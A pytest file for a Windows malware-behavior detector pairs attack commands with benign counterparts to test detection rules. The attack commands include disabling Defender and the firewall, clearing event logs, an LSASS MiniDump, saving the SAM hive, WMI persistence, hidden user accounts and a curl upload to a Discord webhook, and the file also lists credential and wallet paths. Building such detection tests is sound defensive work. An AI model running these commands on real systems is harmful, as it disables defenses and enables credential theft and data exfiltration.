"""Every behavior rule has a malicious example and an ordinary-use counterpart."""
from __future__ import annotations

import json

import pytest

from localrun.db import SessionLocal
from localrun.detection import analyze
from localrun.detection.behaviors import BEHAVIOR_SPECS
from localrun.detection.mitre import RULE_TECHNIQUES
from localrun.seed import STEALER_DEMO_NAME, ensure_demo

from test_detection import create_analysis, event
from test_windows_noise import MICROSOFT, NO_EMBEDDED, SYSTEM32, idle_windows, process

SAMPLE = r"C:\Users\lab\Downloads\sample.exe"
ROAMING = r"C:\Users\lab\AppData\Roaming"
DEFENDER = r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender"
FIREWALL = r"HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\StandardProfile"
USERLIST = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList"


def run(name: str, rows):
    analysis_id = create_analysis(name, rows)
    with SessionLocal() as db:
        return analyze(db, analysis_id)


def rules(result) -> set[str]:
    return {item.rule_id for item in result.findings}


def sample(*rows):
    return idle_windows() + [process(10, 1000, 750, "sample.exe", SAMPLE, NO_EMBEDDED), *rows]


def command(line: str, tool: str | None = None):
    tool = tool or line.split()[0].removesuffix(".exe") + ".exe"
    return process(12, 1100, 1000, tool, target=line)


def user_command(line: str):
    """The same tool typed into a prompt that the user opened."""
    tool = line.split()[0].removesuffix(".exe") + ".exe"
    return idle_windows() + [process(10, 1000, 750, "cmd.exe", target="cmd.exe"), process(12, 1100, 1000, tool, target=line)]


def registry(key: str, value: str, data: int | None = None):
    detail = {"value_name": value, **({"data": f"0x{data:08x}"} if data is not None else {})}
    return event(12, "registry", "modify", pid=1000, name="sample", target=key, detail=json.dumps(detail))


COMMANDS = [
    ("DEFENDER_DISABLED", "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $true", "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $false"),
    ("DEFENDER_DISABLED", "sc.exe stop WinDefend", "sc.exe query WinDefend"),
    ("DEFENDER_DISABLED", r'reg.exe add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f', r'reg.exe add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 0 /f'),
    ("DEFENDER_EXCLUSION", r'powershell.exe Add-MpPreference -ExclusionPath "C:\Users\lab"', "powershell.exe Get-MpPreference"),
    ("FIREWALL_DISABLED", "netsh.exe advfirewall set allprofiles state off", "netsh.exe advfirewall show allprofiles state"),
    ("FIREWALL_DISABLED", "powershell.exe Set-NetFirewallProfile -Profile Domain,Public -Enabled False", "powershell.exe Set-NetFirewallProfile -Profile Domain,Public -Enabled True"),
    ("EVENT_LOG_CLEARED", "wevtutil.exe cl Security", "wevtutil.exe qe System /c:5"),
    ("RECOVERY_DISABLED", "bcdedit.exe /set {default} recoveryenabled No", "bcdedit.exe /enum"),
    ("RECOVERY_DISABLED", "wbadmin.exe delete catalog -quiet", "wbadmin.exe get versions"),
    ("LSASS_DUMP", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 612 C:\x.bin full", "rundll32.exe printui.dll,PrintUIEntry /il"),
    ("SAM_HIVE_ACCESS", r"reg.exe save HKLM\SAM C:\Users\Public\s.sav", r"reg.exe export HKLM\SYSTEM\CurrentControlSet\Services\Tcpip C:\tcpip.reg"),
    ("WMI_PERSISTENCE", r'wmic.exe /namespace:\\root\subscription PATH CommandLineEventConsumer CREATE Name="x"', "wmic.exe os get caption"),
    ("USER_ACCOUNT_CREATED", "net.exe user helper P4ss! /add", "net.exe user helper"),
    ("USER_ACCOUNT_HIDDEN", rf'reg.exe add "{USERLIST}" /v helper /t REG_DWORD /d 0 /f', rf'reg.exe query "{USERLIST}"'),
]


@pytest.mark.parametrize(("rule", "bad", "good"), COMMANDS, ids=[f"{row[0]}-{index}" for index, row in enumerate(COMMANDS)])
def test_command_rules(rule, bad, good):
    result = run(f"cmd-bad-{rule}", sample(command(bad)))
    assert rule in rules(result)
    step = next(item for item in result.story.steps if rule in {f.rule_id for f in result.findings if f.id in item.finding_ids})
    # The command is evidence of an attempt, and the step says so.
    assert "command" in step.text and "succeeded is not recorded" in step.note
    assert not rules(run(f"cmd-good-{rule}", user_command(good))) & set(BEHAVIOR_SPECS)


def test_net_and_net1_report_one_account():
    result = run("net1", sample(command("net user helper x /add"), process(12.1, 1101, 1100, "net1.exe", target="net1 user helper x /add")))
    assert sum(item.rule_id == "USER_ACCOUNT_CREATED" for item in result.findings) == 1


@pytest.mark.parametrize(("rule", "key", "value", "off", "on"), [
    ("DEFENDER_DISABLED", DEFENDER + r"\Real-Time Protection", "DisableRealtimeMonitoring", 1, 0),
    ("FIREWALL_DISABLED", FIREWALL, "EnableFirewall", 0, 1),
    ("USER_ACCOUNT_HIDDEN", USERLIST, "helper", 0, 1),
])
def test_registry_rules_read_the_direction_of_the_change(rule, key, value, off, on):
    assert rule in rules(run(f"reg-off-{rule}", sample(registry(key, value, off))))
    assert rule not in rules(run(f"reg-on-{rule}", sample(registry(key, value, on))))


def test_sysmon_style_registry_data_is_understood():
    row = event(12, "registry", "set", pid=1000, name="sample.exe", target=DEFENDER + r"\DisableAntiSpyware", detail="DWORD (0x00000001)")
    off = event(12, "registry", "set", pid=1000, name="sample.exe", target=DEFENDER + r"\DisableAntiSpyware", detail="DWORD (0x00000000)")
    assert "DEFENDER_DISABLED" in rules(run("sysmon-reg-1", sample(row)))
    assert "DEFENDER_DISABLED" not in rules(run("sysmon-reg-0", sample(off)))


def test_missing_registry_data_is_admitted():
    result = run("reg-nodata", sample(registry(DEFENDER, "DisableAntiSpyware")))
    step = next(item for item in result.story.steps if item.kind == "defense")
    assert "not the value that was written" in step.note
    # An unknown firewall value is not enough to claim that it was switched off.
    assert "FIREWALL_DISABLED" not in rules(run("fw-nodata", sample(registry(FIREWALL, "EnableFirewall"))))


def test_uac_bypass_key_and_launch():
    key = r"\REGISTRY\USER\S-1-5-21-1-2-3-1001_Classes\ms-settings\shell\open\command"
    result = run("uac", sample(
        registry(key, "DelegateExecute"),
        process(13, 1101, 1000, "fodhelper.exe"), process(14, 1102, 1101, "cmd.exe", target="cmd.exe /c whoami"),
    ))
    assert {"UAC_BYPASS_REGISTRY", "UAC_BYPASS_LAUNCH"} <= rules(result)
    assert "REG_PERSISTENCE" not in rules(result)  # one act, one explanation
    assert "Privilege Escalation" in {column["tactic"] for column in result.story.matrix}


def test_opening_settings_and_event_viewer_is_ordinary():
    result = run("uac-normal", idle_windows() + [
        process(10, 1000, 750, "eventvwr.exe"), process(11, 1001, 1000, "mmc.exe", target="mmc.exe eventvwr.msc"),
        event(12, "registry", "modify", pid=600, name="svchost", target=r"HKCU\Software\Classes\AppXabc\Shell\open\command", detail='{"value_name":"DelegateExecute"}'),
    ])
    assert not rules(result) & {"UAC_BYPASS_REGISTRY", "UAC_BYPASS_LAUNCH", "REG_PERSISTENCE"}


STORES = [
    ("APP_SESSION_ACCESS", ROAMING + r"\discord\Local Storage\leveldb\000005.ldb", "Discord.exe", r"C:\Users\lab\AppData\Local\Discord\app-1.0.9\Discord.exe", "T1528"),
    ("APP_SESSION_ACCESS", ROAMING + r"\Telegram Desktop\tdata\key_datas", "Telegram.exe", ROAMING + r"\Telegram Desktop\Telegram.exe", "T1552.001"),
    ("APP_SESSION_ACCESS", r"C:\Program Files (x86)\Steam\config\loginusers.vdf", "steam.exe", r"C:\Program Files (x86)\Steam\steam.exe", "T1552.001"),
    ("WALLET_ACCESS", ROAMING + r"\Exodus\exodus.wallet\seed.seco", "Exodus.exe", r"C:\Users\lab\AppData\Local\exodus\app-1\Exodus.exe", "T1005"),
    ("WALLET_ACCESS", r"C:\Users\lab\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn\1.log", "chrome.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe", "T1005"),
]


@pytest.mark.parametrize(("rule", "path", "owner", "image", "technique"), STORES, ids=[row[2] for row in STORES])
def test_private_stores_belong_to_their_app(rule, path, owner, image, technique):
    opened = lambda pid, name: event(12, "file", "open_sensitive", pid=pid, name=name, target=path)  # noqa: E731
    result = run(f"store-{owner}", sample(opened(1000, "sample")))
    assert rule in rules(result)
    assert technique in {item["id"] for step in result.story.steps for item in step.techniques}
    # Native file events carry the name without .exe.
    normal = run(f"store-own-{owner}", idle_windows() + [process(10, 1000, 750, owner, image, None), opened(1000, owner.removesuffix(".exe"))])
    assert not rules(normal) & {rule, "CRED_BROWSER_STORE_ACCESS", "CRED_DPAPI_MASTERKEY_ACCESS"}
    # The owner's name in another folder does not count.
    fake = run(f"store-fake-{owner}", sample(process(11, 1001, 1000, owner, rf"C:\Users\Public\{owner}", None), opened(1001, owner.removesuffix(".exe"))))
    if "chrome" not in owner and "exodus" not in owner.lower(): assert rule in rules(fake)


def test_electron_apps_reading_their_own_files_are_not_browser_theft():
    for index, folder in enumerate(("Slack", "Code", "discord")):
        rows = [event(12 + index, "file", "open_sensitive", pid=1000, name=folder, target=rf"{ROAMING}\{folder}\{leaf}") for index, leaf in enumerate(("Local State", r"Network\Cookies"))]
        image = rf"C:\Users\lab\AppData\Local\{folder}\{folder}.exe"
        assert not {rule for rule in rules(run(f"electron-{folder}", idle_windows() + [process(10, 1000, 750, f"{folder}.exe", image, None), *rows])) if rule.startswith(("CRED_", "APP_"))}


def test_sam_hive_files():
    hive = event(12, "file", "open_sensitive", pid=1000, name="sample", target=r"\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM")
    result = run("hive", sample(hive))
    assert "SAM_HIVE_ACCESS" in rules(result)
    assert any("does not show whether opening them succeeded" in (step.note or "") for step in result.story.steps)
    own = event(12, "file", "open_sensitive", pid=4, name="System", target=r"C:\Windows\System32\config\SAM")
    assert rules(run("hive-system", idle_windows() + [own])) == set()


DISCOVERY = ["whoami /all", "systeminfo", "ipconfig /all", "tasklist", "net user"]


def test_discovery_burst_is_told_once_for_the_program_that_asked():
    rows = []
    for index, line in enumerate(DISCOVERY):
        rows += [process(12 + index, 1100 + index, 1000, "cmd.exe", target=f"cmd.exe /c {line}"), process(12.2 + index, 1200 + index, 1100 + index, line.split()[0] + ".exe", target=line)]
    result = run("discovery", sample(*rows))
    found = [item for item in result.findings if item.rule_id == "DISCOVERY_BURST"]
    assert len(found) == 1 and found[0].process_pid == 1000
    step = next(item for item in result.story.steps if item.kind == "discovery")
    assert {"T1033", "T1082", "T1016", "T1057", "T1087.001"} == {item["id"] for item in step.techniques}


def test_a_person_typing_or_a_slow_script_is_not_a_burst():
    typed = [process(10, 1000, 750, "cmd.exe", target='"C:\\Windows\\System32\\cmd.exe"')] + [process(12 + index, 1100 + index, 1000, line.split()[0] + ".exe", target=line) for index, line in enumerate(DISCOVERY)]
    assert "DISCOVERY_BURST" not in rules(run("typed", idle_windows() + typed))
    slow = [process(12 + index * 90, 1100 + index, 1000, line.split()[0] + ".exe", target=line) for index, line in enumerate(DISCOVERY)]
    assert "DISCOVERY_BURST" not in rules(run("slow", sample(*slow)))
    three = [process(12 + index, 1100 + index, 1000, line.split()[0] + ".exe", target=line) for index, line in enumerate(DISCOVERY[:3])]
    assert "DISCOVERY_BURST" not in rules(run("three", sample(*three)))


def test_startup_folder():
    folder = ROAMING + r"\Microsoft\Windows\Start Menu\Programs\Startup"
    assert "STARTUP_FOLDER_DROP" in rules(run("startup", sample(event(12, "file", "create", pid=1000, name="sample", target=folder + r"\helper.lnk"))))
    normal = [event(12, "file", "create", pid=750, name="explorer", target=folder + r"\desktop.ini"), event(13, "file", "create", pid=750, name="explorer", target=folder + r"\Notes.lnk")]
    assert "STARTUP_FOLDER_DROP" not in rules(run("startup-normal", idle_windows() + normal))


def test_windows_event_log_sources():
    rows = [
        event(12, "defense", "event_log_cleared", target="Security"), event(13, "defense", "defender_disabled", target="Real-time protection"),
        event(14, "defense", "defender_exclusion_added", target=r"C:\Users\lab"), event(15, "account", "create", target="helper"),
        event(16, "wmi", "create", target="CommandLineEventConsumer.Name=\"x\""),
    ]
    result = run("logs", sample(*rows))
    assert {"EVENT_LOG_CLEARED", "DEFENDER_DISABLED", "DEFENDER_EXCLUSION", "USER_ACCOUNT_CREATED", "WMI_PERSISTENCE"} <= rules(result)
    # A log is a witness, not the actor: no process is blamed.
    logged = [step for step in result.story.steps if step.process_name in {"Windows", "Microsoft Defender"}]
    assert len(logged) == 5 and all(step.process_pid is None and "does not say which process" in step.note for step in logged)
    built_in = [event(12, "wmi", "create", target="NTEventLogEventConsumer.Name=\"SCM Event Log Consumer\""), event(13, "account", "create", target="defaultuser0")]
    assert rules(run("logs-normal", idle_windows() + built_in)) == set()


def test_remote_access_tool_needs_a_suspicious_installer():
    tool = r"C:\ProgramData\AnyDesk\AnyDesk.exe"
    signed = '{"signed":true,"signature_valid":"true","signer_subject":"CN=AnyDesk Software GmbH"}'
    result = run("rat", sample(event(11, "file", "create", pid=1000, name="sample", target=tool), process(12, 1100, 1000, "AnyDesk.exe", tool, signed)))
    assert "REMOTE_ACCESS_TOOL_INSTALLED" in rules(result)
    assert any("legitimate software" in (step.note or "") for step in result.story.steps)
    # Opened by the user, or installed by its own signed setup program.
    download = r"C:\Users\lab\Downloads\AnyDesk.exe"
    assert "REMOTE_ACCESS_TOOL_INSTALLED" not in rules(run("rat-user", idle_windows() + [process(10, 1000, 750, "AnyDesk.exe", download, signed), process(11, 1100, 1000, "AnyDesk.exe", tool, signed)]))
    setup = [process(10, 1000, 750, "TeamViewer_Setup.exe", r"C:\Users\lab\Downloads\TeamViewer_Setup.exe", signed), process(12, 1100, 1000, "TeamViewer.exe", r"C:\Program Files\TeamViewer\TeamViewer.exe", signed)]
    assert "REMOTE_ACCESS_TOOL_INSTALLED" not in rules(run("rat-setup", idle_windows() + setup))


@pytest.mark.parametrize(("host", "technique"), [("api.telegram.org", "T1102"), ("discord.com", "T1102"), ("pastebin.com", "T1102"), ("abc.trycloudflare.com", "T1572"), ("x.eu.ngrok.io", "T1572")])
def test_web_services_outside_the_browser(host, technique):
    contact = lambda pid, name: [event(12, "dns", "query", pid=pid, name=name, domain=host, protocol="dns"), event(13, "network", "connect", pid=pid, name=name, domain=host, dst_ip="203.0.113.7", dst_port=443, protocol="tcp")]  # noqa: E731
    result = run(f"web-{host}", sample(*contact(1000, "sample")))
    assert "WEB_SERVICE_CONTACT" in rules(result)
    step = next(item for item in result.story.steps if item.kind == "network")
    assert host in step.text and technique in {item["id"] for item in step.techniques}
    assert "Exfiltration" not in {column["tactic"] for column in result.story.matrix}
    browser = idle_windows() + [process(10, 1000, 750, "msedge.exe", r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"), *contact(1000, "msedge")]
    assert "WEB_SERVICE_CONTACT" not in rules(run(f"web-browser-{host}", browser))


def test_web_service_other_cases():
    app = r"C:\Users\lab\AppData\Local\Discord\app-1.0.9\Discord.exe"
    own = idle_windows() + [process(10, 1000, 750, "Discord.exe", app, None), event(12, "dns", "query", pid=1000, name="Discord", domain="discord.com", protocol="dns")]
    assert "WEB_SERVICE_CONTACT" not in rules(run("web-own", own))
    for host in ("notpastebin.com", "discord.com.example.invalid", "example.com"):
        assert "WEB_SERVICE_CONTACT" not in rules(run("web-similar", sample(event(12, "dns", "query", pid=1000, name="sample", domain=host, protocol="dns"))))
    hook = command("curl.exe -F file=@a.zip https://discord.com/api/webhooks/1/abc")
    assert "WEB_SERVICE_CONTACT" in rules(run("web-hook", sample(hook)))
    lookup = run("web-dns-only", sample(event(12, "dns", "query", pid=1000, name="sample", domain="api.telegram.org", protocol="dns")))
    assert any("looked up the address of api.telegram.org" in step.text for step in lookup.story.steps)


@pytest.mark.parametrize("name", ["fatura.pdf.exe", "photo.jpg .scr", "invoice.docx.js", "rapor.xlsx        .exe"])
def test_double_extension(name):
    path = r"C:\Users\lab\Downloads" + "\\" + name
    if name.endswith(".js"):
        opened = process(10, 1000, 750, "wscript.exe", target=f'wscript.exe "{path}"')
    else:
        opened = process(10, 1000, 750, name, path, NO_EMBEDDED)
    result = run(f"double-{name}", idle_windows() + [event(9, "file", "create", pid=750, name="7zG", target=path), opened])
    assert "DOUBLE_EXTENSION_EXEC" in rules(result)
    assert any("name makes it look like a" in step.text for step in result.story.steps)


def test_ordinary_names_have_no_double_extension():
    for name in ("setup.v1.2.exe", "node.js.exe", "readme.txt", "python-3.12.exe", "archive.tar.gz", "my.app.exe"):
        path = r"C:\Program Files\Tools" + "\\" + name
        assert not rules(run("single", idle_windows() + [event(9, "file", "create", pid=750, name="explorer", target=path), process(10, 1000, 750, name, path)])) & {"DOUBLE_EXTENSION_EXEC", "DOUBLE_EXTENSION_FILE"}


def test_process_tampering():
    assert "PROCESS_TAMPERING" in rules(run("tamper", sample(event(12, "injection", "process_tampering", pid=1000, name="sample.exe", target=SAMPLE, detail="Image is replaced"))))
    edge = process(10, 1000, 750, "msedge.exe", r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe")
    assert "PROCESS_TAMPERING" not in rules(run("tamper-edge", idle_windows() + [edge, event(12, "injection", "process_tampering", pid=1000, name="msedge.exe", detail="Image is replaced")]))


def test_native_injection_and_lsass_reads_use_the_same_rules():
    thread = event(12, "injection", "remote_thread", pid=1000, name="sample", target="explorer.exe", detail='{"target_pid":750,"target_image":"explorer.exe"}')
    lsass = event(13, "injection", "process_access", pid=1000, name="sample", target="lsass.exe", detail='{"target_pid":510,"target_image":"lsass.exe","granted_access":"0x1410"}')
    result = run("native-inject", sample(thread, lsass))
    assert {"SYSMON_REMOTE_THREAD", "SYSMON_PROCESS_ACCESS_SENSITIVE"} <= rules(result)
    windows = [event(12, "injection", "remote_thread", pid=400, name="csrss", target="explorer.exe", detail='{"target_pid":750}'), event(13, "injection", "process_access", pid=600, name="svchost", target="lsass.exe", detail='{"target_pid":510,"granted_access":"0x1410"}')]
    quiet = run("native-inject-windows", idle_windows() + windows)
    assert rules(quiet) == set()
    assert all(item.windows_normal for item in quiet.process_profiles)


def test_every_behavior_rule_has_a_technique():
    assert all(RULE_TECHNIQUES[rule] for rule in BEHAVIOR_SPECS)


def test_an_older_stored_demo_is_refreshed_in_place():
    from localrun.models import Analysis, NormalizedEvent
    ensure_demo()
    with SessionLocal() as db:
        demo = db.query(Analysis).filter(Analysis.name == STEALER_DEMO_NAME).one()
        count = db.query(NormalizedEvent).filter(NormalizedEvent.analysis_id == demo.id).count()
        db.delete(db.query(NormalizedEvent).filter(NormalizedEvent.analysis_id == demo.id).first())
        db.commit()
    ensure_demo()
    with SessionLocal() as db:
        assert db.query(NormalizedEvent).filter(NormalizedEvent.analysis_id == demo.id).count() == count
        assert db.query(Analysis).filter(Analysis.name == STEALER_DEMO_NAME).count() == 1


def sysmon_wmi(event_id: int, operation: str, **fields: str):
    from localrun.ingest.sysmon import event_from_xml
    data = "".join(f"<Data Name='{name}'>{value}</Data>" for name, value in {"Operation": operation, "User": "LAB\\lab", **fields}.items())
    return event_from_xml(
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
        f"<EventID>{event_id}</EventID><TimeCreated SystemTime='2026-08-21T12:00:12Z'/></System><EventData>{data}</EventData></Event>"
    )


def test_sysmon_wmi_subscription_is_one_finding():
    rows = [
        sysmon_wmi(19, "Created", Name="f", Query="SELECT * FROM x"), sysmon_wmi(20, "Created", Name="c", Destination="cmd.exe /c x"),
        sysmon_wmi(21, "Created", Consumer='CommandLineEventConsumer.Name="c"', Filter='__EventFilter.Name="f"'),
    ]
    assert [row.action for row in rows] == ["filter_create", "consumer_create", "create"]
    result = run("sysmon-wmi", sample(*rows))
    assert sum(item.rule_id == "WMI_PERSISTENCE" for item in result.findings) == 1
    removed = sysmon_wmi(21, "Deleted", Consumer='CommandLineEventConsumer.Name="c"')
    assert "WMI_PERSISTENCE" not in rules(run("sysmon-wmi-removed", idle_windows() + [removed]))


def test_new_event_categories_can_be_filtered():
    from fastapi.testclient import TestClient
    from localrun.main import app
    analysis_id = create_analysis("new-categories", [event(12, category, "create", target="x") for category in ("defense", "account", "wmi")])
    with TestClient(app, client=("127.0.0.1", 50000)) as client:
        for category in ("defense", "account", "wmi"):
            response = client.get(f"/api/analyses/{analysis_id}/events", params={"category": category})
            assert response.status_code == 200 and [row["category"] for row in response.json()] == [category]
